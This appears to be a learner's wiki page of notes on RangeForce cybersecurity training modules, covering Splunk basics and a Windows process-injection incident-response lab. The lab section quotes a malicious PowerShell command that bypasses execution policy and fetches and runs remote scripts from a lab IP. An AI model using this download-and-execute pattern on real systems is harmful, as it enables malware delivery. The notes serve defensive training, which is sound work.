Welcome to the rangeforce wiki!

### PREREQUISITES

Foundational development concepts
Foundational IT concepts
Fundamental knowledge of Windows Operating Systems
Foundational knowledge of information security concepts
Understanding of how to install and configure software and solutions in Linux and Windows
Foundational web application development knowledge

### LEARNING OUTCOMES

Understand how to leverage log files to help find threats
Understanding of Docker networking and security
Understanding of Kubernetes is used to manage clusters and containers
Gain hands-on experience with popular cybersecurity tools like Splunk, WireShark, and Nmap.

### Red Team
Ethical hackers friendly to your organisation, finding holes that malicious individuals
could exploit. Vulnerability exploitation, PenTesting, Black Box Testing, Social Engineering, WebApp Scanning.

### Blue Team
Responsible for protective measures within an organisation. Infrastructure protection, mitigation,
Incident Response(IR), Operational Security, Threat Hunters, and Digital Forensics.


### Splunk: Basics

Overview
Introductory Splunk module for introducing navigation and basic searches.

NICE: SP-ARC
NICE: OV-TEA
NICE: PR-INF
NICE: SP-TRD
NICE: PR-CDA
Logging
NICE: OM-NET
Splunk
SIEM

**Content**

Splunk is a tool that captures, indexes, and correlates real-time data which can then be used to generate graphs, reports, alerts, dashboards, and visualizations.

In this module, you will learn how to use a Splunk instance which is fed by web transaction, database activity, and system security logs. You will also get familiar with this data as well as the search capabilities that Splunk has to offer.

**LEARNING OUTCOMES**

Navigation and perform basic searches in Splunk.

[Splunk Fundamentals 1](https://www.splunk.com/en_us/training/free-courses/splunk-fundamentals-1.html)
You are a new systems and security operations analyst at Buttercup Games. Your company has a Splunk instance which is fed by web transaction, database activity, and system security logs. You need to get familiar with this data as well as the search capabilities that Splunk has to offer.

### Windows-Process Injection IR (Splunk)

Investigate malware running on a Windows workstation.
This course will show you how a combination of sysmon logging and a SIEM like Splunk can be use to gather information about suspicious activity and track down the source of the problem.

**LEARNING OUTCOMES**
Understand how to use Splunk to investigate malware attacks

There is a malware infestation in Contoso.Azure domain. Fortunately, Sysmon is running on the desktop and log files are accessible in your SIEM. You are on a hunt now — it is your job to track down the latest offender.

_**Investigation**_
First, you have to investigate the situation.

_**Stop The Process**_

Stop-Process -Name "spoolsv"

You stopped the hoarding for the moment. Now you need to install a more extensive Sysmon template to track down the source.

_**Gather More Information**_
The senior specialist mentioned that a more sophisticated Sysmon template, based on an open source project by SwiftOnSecurity, has been made available.
`sysmon -c <config file>` to update the running config of sysmon

_**Investigate the Source**_
_**Find the Second Infected Process**_

```
powershell.exe -ep bypass -w 1 -Command "Start-Job { IEX (iwr http://192.168.0.254/get-catz.ps1 -usebasicparsing)} ; while (!(C:\Tools\SysinternalsSuite\Sysmon.exe -accepteula -c | Select-String -Pattern 'google')) { Start-Sleep 2 } ; Start-Sleep 3 ; (IEX (iwr http://192.168.0.254/get-dogs.ps1 -usebasicparsing))"
```
_**Find the Source**_
* https://www.gngrninja.com/script-ninja/2016/5/29/powershell-getting-started-part-10-jobs
* https://devblogs.microsoft.com/scripting/table-of-basic-powershell-commands/

_**Cleanup**_

### Linux Execution Context

### Introduction to Regular Expression

### Cloud Security - Shared Responsibility 

### Docker Introduction

### Kubernetes Introduction

### Metasploit Basics

### CVE-2020-1472 Zerologon

### Vim Usage: Beginner

### Introduction to OSI Networking Model

### Command Injection: Find & Exploit (PHP)

### Web Hosting Basics (Apache)

### Ansible Introduction

### YARA Introduction

### Nmap: Basics

### Firewall Overview

### PCAP Forensics: Wireshark

### Password Cracking
